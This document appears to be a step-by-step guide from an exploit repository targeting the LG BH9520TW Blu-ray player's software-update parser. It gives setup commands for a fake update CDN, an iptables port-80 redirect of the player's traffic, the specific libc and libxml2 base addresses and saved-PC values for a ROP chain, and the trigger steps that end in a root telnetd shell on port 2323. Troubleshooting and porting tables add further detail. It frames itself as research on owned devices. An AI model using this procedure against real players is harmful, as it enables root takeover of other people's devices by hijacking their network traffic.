# 08 — Step-by-step, requirements and troubleshooting

This is the practical guide. Read `docs/03` (base addresses) and `docs/04` (chain) first. The target
must be a device you own. The addresses are for the A build of BD9.748.00; another unit/firmware needs
new offsets/gadgets and a fresh base leak.

## 1. Requirements

- LG BH9520TW (or a compatible BH9520T family unit) with the exact A build (21 MB `bdpprog`,
  libc 2.12.2, libxml2 2.7.6).
- A Linux lab host on the same LAN as the player (Python 3, `iptables`, a free TCP/18081).
- Administrative control of the lab host/router for the port-80 redirect/DNAT. The player and the lab
  host must be able to reach each other.
- The extracted firmware binaries for offline validation (not included): A `bdpprog`, `libc-2.12.2.so`,
  `libxml2.so.2.7.6`.
- The player must be reachable on the LAN; no Internet access is required for the exploit, but the
  update app's connectivity check expects the normal public DNS answer for `acdnus.lge.com`.

## 2. Prepare the offline validation

```bash
cd poc
python3 -m venv .venv
. .venv/bin/activate
pip install -r requirements.txt

export BDPP=/path/to/extraido-A/usr/local/bin/bdpprog
export LIBC=/path/to/libc-2.12.2.so
export XML2=/path/to/extraido-A/usr/lib/libxml2.so.2.7.6
python flow_unicorn_test.py
```

Expected: `IMAGE_SIZE` parse (416 bytes, one callback), saved PC `0x4091d448`, `system` hit with
`r0=0x40a2c450`, and the poweroff `svc` with `r0=0xfee1dead`/`r2=0x4321fedc`/`r7=88`. If the base is
different, update `BASE_LIBC`/`BASE_XML2` in `flow_unicorn_test.py` and the constants in
`rop_a_telnetd.py` only after reading the real maps.

Generate the response (optional; the sample is included):

```bash
python rop_a_telnetd.py --write
# or the oracle:
python rop_a_poweroff.py --write
```

## 3. Verify the base on the target

Use the WebKit/player XSS (`docs/03`) or root to read `/proc/<pid>/maps` of the A `bdpprog`. Confirm:

- `libc-2.12.2.so` base (tested: `0x408fe000`);
- `libxml2` base (tested: `0x4045d000`);
- the scratch page `0x40a2a000–0x40a2d000`;
- the parser geometry (`r7+0x10`, saved PC `r7+0x34`, epilogue `0x86c78e`).

If you cannot read the maps, do not guess. A wrong base normally crashes/freezes the update app; the
player recovers with a power cycle, but the exploit will not work.

## 4. Fake CDN and redirect

```bash
cd poc
FAKE_MODE=rop_stack FAKE_CDN_PORT=18081 python3 fake_cdn_trigger.py
```

On the lab host:

```bash
sudo iptables -t nat -A PREROUTING -s <BLURAY_IP> -p tcp --dport 80 \
  -j REDIRECT --to-ports 18081
```

Keep the DNS answer for `acdnus.lge.com` public. Remove any AdGuard/dnsmasq/hosts rewrite that points
it to a private address. If the lab host is not on the same L2, add the router DNAT + MASQUERADE
fallback. Test the fake CDN from the lab with a POST; see `docs/05`.

## 5. Trigger and connect

1. Power-cycle the player (clears its DNS cache and triggers the boot update check).
2. If needed, open **Settings → Support → Software Update → Check for update**.
3. The fake CDN logs the BE POST; the update UI freezes.
4. `telnet <BLURAY_IP> 2323` or `nc <BLURAY_IP> 2323` → root shell.
5. Run `grep -E "Uid|Gid" /proc/self/status` and `uname -a`.
6. Power-cycle to restore; the player is not flashed.

## 6. Troubleshooting

| Symptom | Check / fix |
|---|---|
| Player says “Retry after checking the network connection” | `acdnus` must not resolve to a private IP. Remove the private rewrite; use normal public DNS + port-80 redirect. |
| DNS resolves but no TCP reaches the fake CDN | Same private-IP rejection; verify the redirect rule matches the player IP and the fake CDN listens on 18081. |
| No BE POST at the fake CDN | The player may be using a cached DNS answer, the redirect rule is missing, or the update check was not triggered. Power-cycle; check the fake CDN log; verify the update menu. |
| BE POST arrives but no port/freeze | Wrong build/base/offset, malformed XML, or `UPDATE_CNT=0`. Validate `flow_unicorn_test.py` with the real binaries; confirm `UPDATE_CNT=1`, `IMAGE_SIZE` 416 bytes, one callback. |
| TV reboots/powers off instead of shell | You are serving the poweroff oracle or a broken chain. Use `rop_a_poweroff.py --write` to isolate the base/pipeline. |
| `2323` open but no shell | The command is `telnetd -l /bin/sh -p 2323 -F`; check `ps`, `/proc/self/status`; the telnetd is root. |
| Works once, then not after reboot | The ROP is RAM-only; repeat the fake CDN/redirect/update check. |
| 2870 DLNA closed | Normal when an app/update/browser is in the foreground; not a crash. |
| Banker/app disappeared | The 3392/1077 app slots were modified during the optional post-exploitation. Restore the `.orig` backups from `docs/06`. |
| Launch bar says “authentication error”/“not connected” | The dock checks connectivity first. Check for leftover port-80 DNAT/redirect rules from the fake-CDN test; deleting them fixed the launch. The LG store/login is dead and only affects store features. Use My Apps if the dock is still blocked. |
| New app 990002 does not run | The app manager requires registration/NCG/app_id; files + `fl_contentslist.xml` alone are not enough. Use a registered slot or the ROP. |
| Raw PCAP missing | It is intentionally not published; it contains cleartext authentication/device metadata. Capture your own with a MAC/IP filter and keep it private. |

## 7. Recovery checklist

- Stop the fake CDN; remove the redirect/DNAT rules.
- Remove the `acdnus` rewrite from AdGuard/dnsmasq/hosts; restore the resolver.
- Power-cycle the player; confirm normal boot and Blu-ray playback.
- If you modified the app slots, restore the `.orig`/`.bak` files from `docs/06`.
- Do not run `SA/IOP Reset`, `1234` SDP upgrade, or any NAND writer. The exploit never needed them.

## 8. Porting to another firmware/unit

1. Identify the live update app: the A build (21 MB) is copied from `/mnt/rootfs_normal`; the B build
   (2.75 MB) is recovery. Confirm with `/proc/<pid>/cmdline`/maps.
2. Locate the BE parser and the `IMAGE_SIZE` copy; find the saved LR offset and the epilogue.
3. Read the real libc/base; build a new chain; test the poweroff oracle first.
4. Keep the XML constraints: valid UTF-8, no `& < >`, no NUL/control; use the adder or a safe-address
   search for unsafe values.
5. Set up the public DNS + transparent redirect; never a private IP rewrite.
6. Only then send a positive `UPDATE_CNT` response. Do not flash.

## 9. Safety

- Do not expose the fake CDN or the telnet/SSH ports to the Internet.
- Do not use a default/blank SSH password; use your own key.
- The player is EOL; a wrong chain can freeze it, but the ROP path does not write NAND. A power cycle
  is the recovery.
- This repository is for research on owned devices; see `docs/09-legal-and-safety.md`.
